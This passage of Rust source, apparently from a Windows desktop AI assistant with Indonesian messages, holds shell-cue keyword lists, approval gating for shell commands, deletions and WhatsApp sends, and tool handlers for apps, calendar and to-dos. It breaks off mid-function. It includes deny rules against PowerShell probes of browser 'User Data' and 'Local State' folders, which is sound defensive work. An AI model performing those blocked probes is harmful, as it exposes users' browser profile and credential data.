        "ukuran folder",
        "shell",
        "script",
        "skrip",
        "jalankan perintah",
        "run command",
        "run script",
        "install ",
        "instal ",
        "uninstall",
        "compile",
        "build ",
        "kill ",
        "matikan proses",
        "kill process",
        "restart laptop",
        "restart komputer",
        "restart pc",
        "restart windows",
        "restart service",
        "shutdown",
        "hibernate",
        "ip address",
        "cek ip",
        "check ip",
        "ping ",
        "port ",
        "netstat",
        "registry",
        "regedit",
        "environment variable",
    ];
    EXPLICIT_SHELL_CUES.iter().any(|c| low.contains(c))
}

/// Enforces minimal PowerShell usage during Live Voice (Hybrid & Native):
/// blocks browser profile/install probes always, and blocks arbitrary `shell` invocations in Live
/// mode when the user is asking for UI clicks, profile selection, app/tab navigation, or general
/// screen actions without explicitly requesting folder/file/download/install/terminal tasks.
pub(crate) fn should_block_shell_in_live_voice(
    live_voice: bool,
    user_text: &str,
    cmd: &str,
) -> Option<&'static str> {
    if is_powershell_ui_hack(cmd) {
        return Some(
            "DITOLAK: Jangan gunakan PowerShell Add-Type / using System / user32 untuk kontrol UI. Gunakan desktop_action, open_app, focus_window, atau draw_guide.",
        );
    }
    if is_browser_install_probe(cmd) {
        return Some(
            "DITOLAK: Jangan mengakses folder instalasi, $env:LOCALAPPDATA, User Data, atau Local State browser lewat PowerShell. Kartu profil dan UI browser sudah terlihat di screenshot — langsung klik dengan desktop_action(action=\"click\", norm_x=..., norm_y=...) atau target!",
        );
    }
    if live_voice && !prompt_explicitly_needs_shell(user_text) {
        return Some(
            "DITOLAK (Aturan Mode Live): Penggunaan PowerShell diminimalkan di mode Live kecuali pengguna secara eksplisit menyuruh cari/kelola folder, download, install, atau perintah terminal. Lihat screenshot layar terbaru lalu langsung gunakan desktop_action(action=\"click\", norm_x=..., norm_y=... / target=...), open_app, focus_window, atau open_tab!",
        );
    }
    None
}

fn is_destructive_shortcut(key: &str) -> bool {
    let kl = key.trim().to_lowercase();
    matches!(
        kl.as_str(),
        "alt+f4" | "delete" | "del" | "shift+delete" | "shift+del" | "ctrl+q"
    )
}

pub(crate) fn step_needs_approval(step: &PlanStep, access_mode: &str) -> Option<(String, String)> {
    let g = |k: &str| step.args.get(k).and_then(|v| v.as_str()).unwrap_or("").trim();
    let important = match step.tool.as_str() {
        "shell" => {
            let cmd = g("cmd");
            if is_read_only_shell(cmd) || is_powershell_ui_hack(cmd) || is_browser_install_probe(cmd) {
                None
            } else {
                Some(("Perlu izin Anda".to_string(), cmd.to_string()))
            }
        }
        "delete_file" => Some((
            "Perlu izin Anda".to_string(),
            format!("Hapus ke Recycle Bin: {}", g("query")),
        )),
        "calendar_delete" => Some((
            "Perlu izin Anda".to_string(),
            format!(
                "Hapus jadwal kalender: {}",
                if !g("title").is_empty() { g("title") } else { g("id") }
            ),
        )),
        "whatsapp" => Some((
            "Perlu izin Anda".to_string(),
            format!("Kirim WhatsApp ke {}: {}", g("contact"), g("message")),
        )),
        "press_key" => {
            if is_destructive_shortcut(g("key")) {
                Some(("Perlu izin Anda".to_string(), friendly_step_label(step)))
            } else {
                None
            }
        }
        "desktop_act" => {
            if g("action").eq_ignore_ascii_case("key") && is_destructive_shortcut(g("key")) {
                Some(("Perlu izin Anda".to_string(), friendly_step_label(step)))
            } else {
                None
            }
        }
        _ => None,
    };
    if important.is_some() || !access_mode.trim().eq_ignore_ascii_case("manual") {
        return important;
    }

    match step.tool.as_str() {
        "web_search" => Some(("Cari di internet".to_string(), g("query").to_string())),
        "web_fetch" => Some(("Ambil halaman web".to_string(), g("url").to_string())),
        "weather" => Some((
            "Cek cuaca".to_string(),
            if g("location").is_empty() {
                "Lokasi saat ini".to_string()
            } else {
                g("location").to_string()
            },
        )),
        "currency_rate" | "rate_usd_idr" => {
            Some(("Cek kurs mata uang".to_string(), friendly_step_label(step)))
        }
        "shell" => {
            let cmd = g("cmd");
            if is_powershell_ui_hack(cmd) || is_browser_install_probe(cmd) {
                None
            } else {
                Some(("Jalankan perintah".to_string(), cmd.to_string()))
            }
        }
        "open_app" | "open_tab" | "youtube" | "youtube_play" | "spotify" | "search_file"
        | "read_file" | "shelf_add" | "diagnose_system" | "browser_snapshot" | "browser_act"
        | "desktop_snapshot" | "desktop_act" | "type_text" | "press_key" | "volume" | "media"
        | "theme" | "calendar_add" | "calendar_update" | "todo_add" | "todo_done"
        | "reminder_add" | "memory_save" | "memory_delete" => {
            Some(("Izinkan aksi AI?".to_string(), friendly_step_label(step)))
        }
        "calendar_list" | "todo_list" | "notifs_list" | "memory_list" | "list_windows"
        | "focus_window" | "screen_inspect" | "draw_guide" | "clear_guide" | "inspect_ui_table"
        | "desktop_action" | "background_act" | "dexter_point" => None,
        "selabar_integration"
            if matches!(g("action"), "status" | "open_settings") =>
        {
            None
        }
        _ => Some(("Izinkan aksi AI?".to_string(), friendly_step_label(step))),
    }
}

fn resolve_target_url(site: &str, explicit_url: Option<&str>) -> String {
    if let Some(u) = explicit_url {
        let t = u.trim();
        if !t.is_empty() {
            return if t.starts_with("http://") || t.starts_with("https://") {
                t.to_string()
            } else {
                format!("https://{}", t)
            };
        }
    }
    if let Some(known) = web_url_for(site) {
        return known.to_string();
    }
    let clean = site.trim();
    if clean.starts_with("http://") || clean.starts_with("https://") {
        clean.to_string()
    } else if clean.contains('.') && !clean.contains(' ') {
        format!("https://{}", clean)
    } else {
        format!("https://{}.com", clean.to_lowercase().replace(' ', ""))
    }
}

async fn execute_tool(
    svc: &BackendServices,
    tool: &str,
    args: &Map<String, Value>,
    needs_wa_gate: bool,
) -> Result<String, String> {
    execute_tool_ext(svc, tool, args, needs_wa_gate, None).await
}

async fn execute_tool_ext(
    svc: &BackendServices,
    tool: &str,
    args: &Map<String, Value>,
    needs_wa_gate: bool,
    cancel: Option<Arc<AtomicBool>>,
) -> Result<String, String> {
    let g_str = |k: &str| args.get(k).and_then(|v| v.as_str()).unwrap_or("").trim().to_string();

    match tool {
        "diagnose_system" => Ok(ask::slow_answer().await),
        "list_windows" => {
            let wins = tokio::task::spawn_blocking(system::list_visible_windows_info)
                .await
                .unwrap_or_default();
            if wins.is_empty() {
                return Ok("Tidak ada jendela aplikasi terbuka.".to_string());
            }
            let lines: Vec<String> = wins
                .iter()
                .take(30)
                .enumerate()
                .map(|(i, (hwnd, stem, title))| {
                    format!("{}. [0x{:x}] [{}] {}", i + 1, hwnd, stem, title)
                })
                .collect();
            Ok(format!("Jendela terbuka ({}):\n{}", wins.len(), lines.join("\n")))
        }
        "focus_window" => {
            let target = {
                let t = g_str("target");
                if t.is_empty() { g_str("app") } else { t }
            };
            if target.is_empty() {
                return Err("target jendela kosong".to_string());
            }
            let q = target.clone();
            let found = tokio::task::spawn_blocking(move || system::focus_running_window_by_query(&q))
                .await
                .ok()
                .flatten();
            if let Some((_, title)) = found {
                Ok(format!("Jendela '{}' difokuskan.", title))
            } else {
                Err(format!("Tidak ada jendela terbuka yang cocok dengan '{}'. Gunakan open_app untuk meluncurkannya.", target))
            }
        }
        "open_app" => {
            let key = {
                let mut k = String::new();
                for alias in ["app", "name", "app_name", "application", "target", "query"] {
                    let cand = g_str(alias);
                    if !cand.is_empty() {
                        k = cand;
                        break;
                    }
                }
                k
            };
            if key.is_empty() {
                return Err("nama aplikasi kosong".to_string());
            }
            // 1. ALWAYS check already-running visible windows FIRST (so e.g. Phi Browser / Antigravity focuses immediately!)
            let key_q = key.clone();
            if let Some((_, title)) =
                tokio::task::spawn_blocking(move || system::focus_running_window_by_query(&key_q))
                    .await
                    .ok()
                    .flatten()
            {
                crate::backend::logfile::append(&format!(
                    "[open_app] query=\"{}\" matched=running_window title=\"{}\"",
                    key,
                    title.chars().take(60).collect::<String>()
                ));
                return Ok(format!("{} sudah terbuka dan difokuskan.", title));
            }

            // 2. Search installed apps (AppsFolder + Start Menu + Desktop + LocalAppData + Program Files)
            let terms = crate::logic::intent::normalize_app_query(&key);
            let match_installed = |apps: &[crate::events::InstalledApp]| -> Option<(i32, String, String)> {
                let mut best: Option<(i32, String, String)> = None;
                for a in apps {
                    let name_low = a.name.to_lowercase();
                    let name_norm: String = name_low.chars().filter(|c| c.is_alphanumeric()).collect();
                    for t in &terms {
                        let t_norm: String = t.chars().filter(|c| c.is_alphanumeric()).collect();
                        let tier = if name_low == *t || (!t_norm.is_empty() && name_norm == t_norm) {
                            40
                        } else if name_low.starts_with(t)
                            || (!t_norm.is_empty() && name_norm.starts_with(&t_norm))
                        {
                            30
                        } else if name_low.contains(t)
                            || (t_norm.len() >= 3 && name_norm.contains(&t_norm))
                        {
                            20
                        } else if let Some(d) =
                            crate::logic::intent::fuzzy_app_name_match(&t_norm, &name_norm)
                        {
                            if d <= 1 { 15 } else { 10 }
                        } else {
                            0
                        };
                        if tier > 0 && best.as_ref().map(|b| tier > b.0).unwrap_or(true) {
                            best = Some((tier, a.id.clone(), a.name.clone()));
                        }
                    }
                }
                best
            };

            let apps = tokio::task::spawn_blocking(|| system::list_installed_apps(false))
                .await
                .unwrap_or_default();
            let mut installed_snapshot = apps;
            let mut best = match_installed(&installed_snapshot);
            if best.is_none() {
                installed_snapshot = tokio::task::spawn_blocking(|| system::list_installed_apps(true))
                    .await
                    .unwrap_or_default();
                best = match_installed(&installed_snapshot);
            }
            if let Some((_, id, name)) = best {
                if system::launch_app(&id, &name) {
                    // If the app is already running hidden in the System Tray (e.g. ZapFast) and
                    // ignored second-instance launch, give it 350ms to surface, then safely restore
                    // its real captioned hidden main window if still not visible.
                    let key_chk = key.clone();
                    let terms_chk = terms.clone();
                    tokio::time::sleep(Duration::from_millis(350)).await;
                    let _ = tokio::task::spawn_blocking(move || {
                        if system::focus_running_window_by_query(&key_chk).is_none() {
                            let _ = system::restore_hidden_main_window_by_query(&terms_chk);
                        }
                    })
                    .await;
                    crate::backend::logfile::append(&format!(
                        "[open_app] query=\"{}\" matched=installed name=\"{}\"",
                        key, name
                    ));
                    return Ok(format!("{} dibuka.", name));
                }
            }
            // 3. Check running tray-minimized hidden main window or local app executable
            let terms_hid = terms.clone();
            if let Some((_, title)) =
                tokio::task::spawn_blocking(move || system::restore_hidden_main_window_by_query(&terms_hid))
                    .await
                    .ok()
                    .flatten()
            {
                crate::backend::logfile::append(&format!(
                    "[open_app] query=\"{}\" matched=hidden_tray_window title=\"{}\"",
                    key,
                    title.chars().take(60).collect::<String>()
                ));
                return Ok(format!("{} dibuka dari tray.", title));
            }
            let terms_c = terms.clone();
            if let Some((exe_path, app_name)) =
                tokio::task::spawn_blocking(move || system::find_running_or_local_app_exe(&terms_c))
                    .await
                    .ok()
                    .flatten()
            {
                if system::launch_app(&exe_path, &app_name) {
                    crate::backend::logfile::append(&format!(
                        "[open_app] query=\"{}\" matched=process_or_local name=\"{}\"",
                        key, app_name
                    ));
                    return Ok(format!("{} dibuka.", app_name));
                }
            }
            // 4. Fallback: web-first apps (e.g., youtube/whatsapp/gmail/github)
            if let Some(url) = web_url_for(&key) {
                let res = system::open_url_in_active_browser(url, true).await;
                if res.get("ok").and_then(|v| v.as_bool()) == Some(true) {
                    set_last_site(Some(format!("{}.com", key.to_lowercase())));
                    return Ok(format!("{} dibuka di browser.", key));
                }
            }
            // 5. Built-in Windows fast-path executables ONLY (never pass unvalidated plain names
            // to `shell:AppsFolder\`, which falsely returns success on Windows and hides suggestions!)
            for cand in &terms {
                if let Some(builtin_exe) = system::resolve_builtin_windows_exe(cand) {
                    if system::open_uri_via_shell(builtin_exe) {
                        crate::backend::logfile::append(&format!(
                            "[open_app] query=\"{}\" matched=builtin exe=\"{}\"",
                            key, builtin_exe
                        ));
                        return Ok(format!("{} dibuka.", cand));
                    }
                }
            }
            let key_norm: String = key
                .to_lowercase()
                .chars()
                .filter(|c| c.is_alphanumeric())
                .collect();
            let mut suggestions: Vec<(usize, String)> = installed_snapshot
                .iter()
                .filter_map(|a| {
                    let an: String = a
                        .name
                        .to_lowercase()
                        .chars()
                        .filter(|c| c.is_alphanumeric())
                        .collect();
                    if an.is_empty() || key_norm.is_empty() {
                        return None;
                    }
                    let prefix_hit = an.starts_with(key_norm.chars().next().unwrap_or('\0'));
                    let overlap = an.contains(&key_norm) || key_norm.contains(&an);
                    if overlap || prefix_hit {
                        let score = if overlap { 0 } else { 1 };
                        Some((score, a.name.clone()))
                    } else {
                        None
                    }
                })
                .collect();
            suggestions.sort();
            suggestions.dedup_by(|a, b| a.1.eq_ignore_ascii_case(&b.1));
            let hint_str = suggestions
                .into_iter()
                .take(5)
                .map(|(_, n)| n)
                .collect::<Vec<_>>()
                .join(", ");
            crate::backend::logfile::append(&format!(
                "[open_app] query=\"{}\" status=not_found suggestions=\"{}\"",
                key, hint_str
            ));
            if hint_str.is_empty() {
                Err(format!(
                    "{} tidak ditemukan di jendela terbuka maupun aplikasi terinstal.",
                    key
                ))
            } else {
                Err(format!(
                    "{} tidak ditemukan persis. Aplikasi terinstal yang mirip: {}. Coba panggil open_app dengan salah satu nama persis tersebut.",
                    key, hint_str
                ))
            }
        }
        "open_tab" => {
            let raw_site = g_str("site");
            let site = match raw_site.to_lowercase().as_str() {
                "wa" | "wa web" | "whatsapp web" => "whatsapp".to_string(),
                "yt" => "youtube".to_string(),
                "gmeet" | "google meet" => "meet".to_string(),
                _ => raw_site,
            };
            let url_arg = args.get("url").and_then(|v| v.as_str());
            let browser = args.get("browser").and_then(|v| v.as_str());
            let target = resolve_target_url(&site, url_arg);
            let res = system::open_url_in_browser(&target, browser, true, false).await;
            if res.get("ok").and_then(|v| v.as_bool()) == Some(true) {
                let domain = target
                    .trim_start_matches("https://")
                    .trim_start_matches("http://")
                    .split('/')
                    .next()
                    .unwrap_or("")
                    .trim_start_matches("www.")
                    .to_string();
                set_last_site(Some(domain));
                let label = if site.is_empty() { "Tab".to_string() } else { site };
                if res.get("reused").and_then(|v| v.as_bool()) == Some(true) {
                    Ok(format!("Tab {} sudah terbuka.", label))
                } else {
                    Ok(format!("{} dibuka.", label))
                }
            } else {
                Err("gagal membuka tab".to_string())
            }
        }
        "volume" => {
            let level = args.get("level").and_then(|v| v.as_i64());
            let delta = args.get("delta").and_then(|v| v.as_i64());
            let res = system::set_volume(level, delta).await;
            if res.get("ok").and_then(|v| v.as_bool()) == Some(true) {
                let actual = res.get("level").and_then(|v| v.as_i64()).unwrap_or(50);
                Ok(format!("Volume {}%.", actual))
            } else {
                Err("gagal mengatur volume".to_string())
            }
        }
        "media" => {
            let raw_act = g_str("action").to_lowercase();
            let act = match raw_act.as_str() {
                "next" | "skip" | "lanjut" => "next",
                "previous" | "prev" | "back" | "sebelumnya" => "previous",
                _ => "play-pause",
            };
            if smtc::send_media_key(act) {
                Ok("Kontrol media dijalankan.".to_string())
            } else {
                Err("tidak ada pemutar media aktif".to_string())
            }
        }
        "youtube" => {
            let q = g_str("query");
            if q.is_empty() {
                return Err("query youtube kosong".to_string());
            }
            let browser = args.get("browser").and_then(|v| v.as_str());
            let url = format!(
                "https://www.youtube.com/results?search_query={}",
                lrc::urlencode(&q)
            );
            let _ = system::open_url_in_browser(&url, browser, true, true).await;
            set_last_site(Some("youtube.com".to_string()));
            Ok(format!("Mencari {} di YouTube.", q))
        }
        "youtube_play" => {
            let q = g_str("query");
            let ch = g_str("channel");
            let browser = args.get("browser").and_then(|v| v.as_str());
            let newest = args
                .get("newest")
                .and_then(|v| v.as_bool())
                .unwrap_or_else(|| {
                    let low = q.to_lowercase();
                    low.contains("terbaru") || low.contains("paling baru")
                });
            let search_q = if !ch.is_empty() && !q.to_lowercase().contains(&ch.to_lowercase()) {
                format!("{} {}", ch, q)
            } else {
                q.clone()
            };
            let res = system::youtube_search(&search_q, newest).await;
            if let Some(vurl) = res.get("url").and_then(|v| v.as_str()) {
                let _ = system::open_url_in_browser(vurl, browser, true, true).await;
                set_last_site(Some("youtube.com".to_string()));
                let vtitle = res.get("title").and_then(|v| v.as_str()).unwrap_or(&search_q);
                Ok(format!("Memutar: {}", vtitle))
            } else {
                let fallback = format!(
                    "https://www.youtube.com/results?search_query={}",
                    lrc::urlencode(&search_q)
                );
                let _ = system::open_url_in_browser(&fallback, browser, true, true).await;
                Err("gagal menemukan video YouTube".to_string())
            }
        }
        "spotify" => {
            let q = g_str("query");
            if q.is_empty() {
                return Err("query spotify kosong".to_string());
            }
            let uri = format!("spotify:search:{}", lrc::urlencode(&q));
            if system::open_spotify_uri(&uri) {
                Ok(format!("Mencari {} di Spotify.", q))
            } else {
                let web = format!("https://open.spotify.com/search/{}", lrc::urlencode(&q));
                let _ = system::open_url_smart(&web).await;
                Ok(format!("Mencari {} di Spotify Web.", q))
            }
        }
        "whatsapp" => {
            let contact = g_str("contact");
            let message = g_str("message");
            if contact.is_empty() || message.is_empty() {
                return Err("kontak atau pesan kosong".to_string());
            }
            if needs_wa_gate {
                let ok = request_user_approval(
                    svc,
                    "whatsapp",
                    &format!("Kirim WhatsApp ke {}?", contact),
                    &message,
                )
                .await;
                if !ok {
                    return Err("pengiriman WhatsApp dibatalkan".to_string());
                }
            }
            let digits: String = contact.chars().filter(|c| c.is_ascii_digit()).collect();
            let only_phone_chars = contact
                .chars()
                .all(|c| c.is_ascii_digit() || matches!(c, '+' | '-' | ' ' | '(' | ')'));
            let enc_msg = lrc::urlencode(&message);
            let url = if only_phone_chars && digits.len() >= 8 {
                format!("https://web.whatsapp.com/send?phone={}&text={}", digits, enc_msg)
            } else {
                format!("https://web.whatsapp.com/send?text={}", enc_msg)
            };
            let _ = system::open_url_smart(&url).await;
            set_last_site(Some("web.whatsapp.com".to_string()));
            Ok(format!("WhatsApp ke {} disiapkan.", contact))
        }
        "type_text" => {
            let text = g_str("text");
            if text.is_empty() {
                return Err("teks kosong".to_string());
            }
            let hwnd = svc.ui.get_hwnd();
            match win::paste_text(&text, hwnd) {
                Ok(()) => {
                    record_clipboard_text(svc, &text);
                    Ok("Teks ditempel.".to_string())
                }
                Err(_) => {
                    crate::backend::clipboard::copy_text_silent(&text);
                    record_clipboard_text(svc, &text);
                    Ok("Teks disalin, tekan Ctrl V.".to_string())
                }
            }
        }
        "press_key" => {
            let key = g_str("key");
            win::send_keys(&key)?;
            Ok(format!("Tombol {} dikirim.", key))
        }
        "theme" => {
            let mode = g_str("mode");
            let res = system::toggle_theme(&mode).await;
            if res.get("ok").and_then(|v| v.as_bool()) == Some(true) {
                Ok(format!(
                    "Tema diubah ke {}.",
                    if mode.eq_ignore_ascii_case("light") { "terang" } else { "gelap" }
                ))
            } else {
                Err("gagal mengubah tema".to_string())
            }
        }
        "search_file" => {
            let query = g_str("query");
            let hint = args.get("hint").and_then(|v| v.as_str());
            let pin_shelf = args.get("add_to_shelf").and_then(|v| v.as_bool()) == Some(true);
            let res = system::search_files(&query, hint).await;
            let hits: Vec<FileHit> = serde_json::from_value(res).unwrap_or_default();
            if hits.is_empty() {
                return Err(format!("file '{}' tidak ditemukan", query));
            }
            if let Ok(v) = serde_json::to_value(hits.iter().take(30).cloned().collect::<Vec<_>>()) {
                svc.store.set(Some(&svc.ui), "dnSearchResults", v);
            }
            if pin_shelf {
                add_to_shelf(svc, &hits[0].path);
            }
            let lines: Vec<String> = hits
                .iter()
                .take(15)
                .enumerate()
                .map(|(i, h)| format!("{}. {} — {}", i + 1, h.name, h.path))
                .collect();
            let mut out = format!("Ditemukan {} file:\n{}", hits.len(), lines.join("\n"));
            if pin_shelf {
                out.push_str(&format!("\n(File pertama '{}' ditambahkan ke Shelf.)", hits[0].name));
            }
            Ok(out)
        }
        "read_file" => {
            let path = g_str("path");
            let max_chars = args
                .get("max_chars")
                .and_then(|v| v.as_u64())
                .unwrap_or(6000) as usize;
            let p_clone = path.clone();
            tokio::task::spawn_blocking(move || system::read_local_file_text(&p_clone, max_chars))
                .await
                .map_err(|e| e.to_string())?
        }
        "shelf_add" => {
            let path = g_str("path");
            if path.is_empty() {
                return Err("path file kosong".to_string());
            }
            let p = std::path::Path::new(&path);
            if !p.exists() {
                return Err(format!("file tidak ditemukan di path: {}", path));
            }
            add_to_shelf(svc, &path);
            let name = p.file_name().and_then(|n| n.to_str()).unwrap_or(&path);
            Ok(format!("Ditambahkan ke Shelf: {} ({})", name, path))
        }
        "delete_file" => {
            let query = g_str("query");
            let hint = args.get("hint").and_then(|v| v.as_str());
            let res = system::search_files(&query, hint).await;
            let hits: Vec<FileHit> = serde_json::from_value(res).unwrap_or_default();
            let Some(first) = hits.first() else {
                return Err(format!("file '{}' tidak ditemukan", query));
            };
            system::delete_to_recycle_bin(&first.path)?;
            Ok(format!("{} dipindahkan ke Recycle Bin.", first.name))
        }
        "todo_list" => {
            let list: Vec<TodoItem> =
                serde_json::from_value(svc.store.get("todos")).unwrap_or_default();
            if list.is_empty() {
                return Ok("Daftar tugas kosong.".to_string());
            }
            let lines: Vec<String> = list
                .iter()
                .map(|t| format!("[{}] [{}] {}", t.id, if t.done { "x" } else { " " }, t.label))
                .collect();
            Ok(lines.join("\n"))
        }
        "todo_add" => {
            let text = g_str("text");
            if text.is_empty() {
                return Err("teks tugas kosong".to_string());
            }
            let mut list: Vec<TodoItem> =
                serde_json::from_value(svc.store.get("todos")).unwrap_or_default();
            list.push(TodoItem {
                id: format!("dnv-{}", now_unix_ms()),
                label: text.clone(),
                done: false,
            });
            if let Ok(v) = serde_json::to_value(&list) {
                svc.store.set(Some(&svc.ui), "todos", v);
            }
            Ok(format!("Ditambahkan ke to-do: {}.", text))
        }
        "todo_done" => {
            let id = g_str("id");
            let query = g_str("query").to_lowercase();
            let mut list: Vec<TodoItem> =
                serde_json::from_value(svc.store.get("todos")).unwrap_or_default();
            let pos = if !id.is_empty() {
                list.iter().position(|t| t.id.eq_ignore_ascii_case(&id))
            } else if !query.is_empty() {
                list.iter()
                    .position(|t| !t.done && t.label.to_lowercase().contains(&query))
            } else {
                None
            };
            let Some(idx) = pos else {
                return Err("tugas tidak ditemukan".to_string());
            };
            list[idx].done = true;
            let lbl = list[idx].label.clone();
            if let Ok(v) = serde_json::to_value(&list) {
                svc.store.set(Some(&svc.ui), "todos", v);
            }
            Ok(format!("Tugas '{}' ditandai selesai.", lbl))
        }
        "reminder_add" => {
            let text_raw = g_str("text");
            let text = if text_raw.is_empty() {
                "Pengingat".to_string()
            } else {
                text_raw
            };
            let start_s = g_str("start");
            let due = if let Some(ms) = args.get("at").and_then(|v| v.as_i64()) {
                ms
            } else if let Some(mins) = args.get("minutes").and_then(|v| v.as_i64()) {
                now_unix_ms() + mins.max(1) * 60_000
            } else if !start_s.is_empty() {
                let norm = start_s.replace(' ', "T");
                let iso: String = norm.chars().take(16).collect();
                NaiveDateTime::parse_from_str(&iso, "%Y-%m-%dT%H:%M")
                    .ok()
                    .and_then(|ndt| Local.from_local_datetime(&ndt).single())
                    .map(|dt| dt.timestamp_millis())
                    .unwrap_or_else(|| now_unix_ms() + 3_600_000)
            } else {
                now_unix_ms() + 3_600_000
            };
            let mut list: Vec<ReminderItem> =
                serde_json::from_value(svc.store.get("reminders")).unwrap_or_default();
            list.push(ReminderItem {
                id: format!("dnr-{}", now_unix_ms()),
                at: due,
                message: text.clone(),
            });
            if let Ok(v) = serde_json::to_value(&list) {
                svc.store.set(Some(&svc.ui), "reminders", v);
            }
            Ok(format!("Pengingat dipasang: {}.", text))
        }
        "calendar_list" => {
            let mut list: Vec<CalendarEvent> =
                serde_json::from_value(svc.store.get("calendarEvents")).unwrap_or_default();
            list.sort_by_key(|e| e.at);
            let date_arg = g_str("date").to_lowercase();
            let now = Local::now();
            if date_arg == "today" || date_arg == "hari ini" {
                let d = now.format("%Y-%m-%d").to_string();
                list.retain(|e| e.date == d);
            } else if date_arg == "tomorrow" || date_arg == "besok" {
                let d = (now + ChronoDur::days(1)).format("%Y-%m-%d").to_string();
                list.retain(|e| e.date == d);
            } else if !date_arg.is_empty() && date_arg != "all" && date_arg != "semua" {
                list.retain(|e| e.date == date_arg);
            } else if date_arg.is_empty() {
                let cutoff = now_unix_ms() - 3_600_000;
                let upcoming: Vec<CalendarEvent> =
                    list.iter().filter(|e| e.at >= cutoff).cloned().collect();
                if !upcoming.is_empty() {
                    list = upcoming;
                } else if list.len() > 10 {
                    list = list[list.len() - 10..].to_vec();
                }
            }
            if list.is_empty() {
                return Ok("Tidak ada jadwal di kalender SelaBar untuk filter tersebut.".to_string());
            }
            let lines: Vec<String> = list
                .iter()
                .map(|e| {
                    if e.note.is_empty() {
                        format!("[{}] {} {} — {}", e.id, e.date, e.time, e.title)
                    } else {
                        format!("[{}] {} {} — {} ({})", e.id, e.date, e.time, e.title, e.note)
                    }
                })
                .collect();
            Ok(lines.join("\n"))
        }
        "calendar_add" => {
            let mut title = g_str("title");
            if title.is_empty() {
                title = g_str("text");
            }
            let mut note = g_str("note");
            if note.is_empty() {
                if let Some(link) = system::detect_meeting_link(&title) {
                    note = link.url.clone();
                    let mut cleaned = title.replace(&link.url, "");
                    for tail in ["berikut linknya", "dengan link", "linknya", "link"] {
                        if let Some(idx) = cleaned.to_ascii_lowercase().rfind(tail) {
                            let tail_end = idx + tail.len();
                            if cleaned[tail_end..].trim().trim_matches(&[':', ',', '-', '.'][..]).is_empty() {
                                cleaned = cleaned[..idx].to_string();
                            }
                        }
                    }
                    title = cleaned
                        .trim()
                        .trim_end_matches(&[':', ',', '-', ' '][..])
                        .trim()
                        .to_string();
                }
            }
            if title.is_empty() {
                title = "Jadwal".to_string();
            }
            let raw_start = g_str("start");
            let mut at_iso = if raw_start.chars().count() >= 16 && raw_start.contains('T') {
                raw_start.chars().take(16).collect::<String>()
            } else if raw_start.len() >= 10 && raw_start.contains(' ') {
                let rep = raw_start.replacen(' ', "T", 1);
                rep.chars().take(16).collect()
            } else if let Some(p) = ask::parse_schedule(&format!("{} {}", title, raw_start)) {
                p.at_iso
            } else {
                Local::now().format("%Y-%m-%dT%H:00").to_string()
            };
            if at_iso.len() == 10 {
                at_iso.push_str("T09:00");
            }
            let prop = ScheduleProposal {
                title: title.clone(),
                at_iso: at_iso.clone(),
                note: note.clone(),
            };
            let saved_ev = ask::accept_proposal_to_calendar(&svc.store, &svc.ui, &prop);
            let st_c = svc.store.clone();
            let ui_c = svc.ui.clone();
            svc.rt.spawn(async move {
                crate::backend::gcal::push_create_event(st_c, ui_c, saved_ev).await;
            });
            let note_info = if note.is_empty() {
                String::new()
            } else {
                format!(" [{}]", note)
            };
            Ok(format!(
                "Jadwal '{}' ditambahkan ke Calendar ({}){}.",
                title,
                at_iso.replace('T', " "),
                note_info
            ))
        }
        "calendar_update" => {
            let id = g_str("id");
            let match_title = g_str("title").to_lowercase();
            let new_title = g_str("new_title");
            let start = g_str("start");
            let has_note = args.contains_key("note");
            let note = g_str("note");
            let mut list: Vec<CalendarEvent> =
                serde_json::from_value(svc.store.get("calendarEvents")).unwrap_or_default();
            let pos = if !id.is_empty() {
                list.iter().position(|e| e.id.eq_ignore_ascii_case(&id))
            } else if !match_title.is_empty() {
                list.iter()
                    .enumerate()
                    .filter(|(_, e)| e.title.to_lowercase().contains(&match_title))
                    .max_by_key(|(_, e)| e.at)
                    .map(|(i, _)| i)
            } else {
                list.iter()
                    .enumerate()
                    .max_by_key(|(_, e)| e.at)
                    .map(|(i, _)| i)
            };
            let Some(idx) = pos else {
                return Err("jadwal kalender tidak ditemukan".to_string());
            };
            if !new_title.is_empty() {
                list[idx].title = new_title;
            }
            if !start.is_empty() {
                let norm = start.replace(' ', "T");
                let iso: String = norm.chars().take(16).collect();
                if let Some((d, t)) = iso.split_once('T') {
                    list[idx].date = d.to_string();
                    list[idx].time = t.chars().take(5).collect();
                    if let Ok(ndt) = NaiveDateTime::parse_from_str(&iso, "%Y-%m-%dT%H:%M") {
                        if let Some(dt) = Local.from_local_datetime(&ndt).single() {
                            list[idx].at = dt.timestamp_millis();
                        }
                    }
                }
            }
            if has_note {
                list[idx].note = note;
            }
            let updated = list[idx].clone();
            if let Ok(v) = serde_json::to_value(&list) {
                svc.store.set(Some(&svc.ui), "calendarEvents", v);
            }
            if !updated.gcal_id.trim().is_empty() {
                let st_c = svc.store.clone();
                let ui_c = svc.ui.clone();
                let ev_c = updated.clone();
                svc.rt.spawn(async move {
                    crate::backend::gcal::push_update_event(st_c, ui_c, ev_c).await;
                });
            }
            Ok(format!(
                "Jadwal '{}' diperbarui ({} {}){}.",
                updated.title,
                updated.date,
                updated.time,
                if updated.note.is_empty() {
                    String::new()
                } else {
                    format!(" [{}]", updated.note)
                }
            ))
        }
        "calendar_delete" => {
            let id = g_str("id");
            let title = g_str("title").to_lowercase();
            let mut list: Vec<CalendarEvent> =
                serde_json::from_value(svc.store.get("calendarEvents")).unwrap_or_default();
            let pos = if !id.is_empty() {
                list.iter().position(|e| e.id.eq_ignore_ascii_case(&id))
            } else if !title.is_empty() {
                list.iter().position(|e| e.title.to_lowercase().contains(&title))
            } else {
                None
            };
            let Some(idx) = pos else {
                return Err("jadwal tidak ditemukan".to_string());
            };
            let removed = list.remove(idx);
            if let Ok(v) = serde_json::to_value(&list) {
                svc.store.set(Some(&svc.ui), "calendarEvents", v);
            }
            if !removed.gcal_id.trim().is_empty() {
                let st_c = svc.store.clone();
                let ui_c = svc.ui.clone();
                let cid = removed.gcal_calendar_id.clone();
                let gid = removed.gcal_id.clone();
                svc.rt.spawn(async move {
                    crate::backend::gcal::push_delete_event(st_c, ui_c, cid, gid).await;
                });
            }
            Ok(format!("Jadwal '{}' ({} {}) dihapus.", removed.title, removed.date, removed.time))
        }
        "notifs_list" => {
            let mut list: Vec<NotifEntry> =
                serde_json::from_value(svc.store.get("dnNotifList")).unwrap_or_default();
            let unread_only = args
                .get("unread_only")
                .and_then(|v| v.as_bool())
                .unwrap_or(false);
            if unread_only {
                list.retain(|n| !n.read);
            }
            let limit = args
                .get("limit")
                .and_then(|v| v.as_u64())
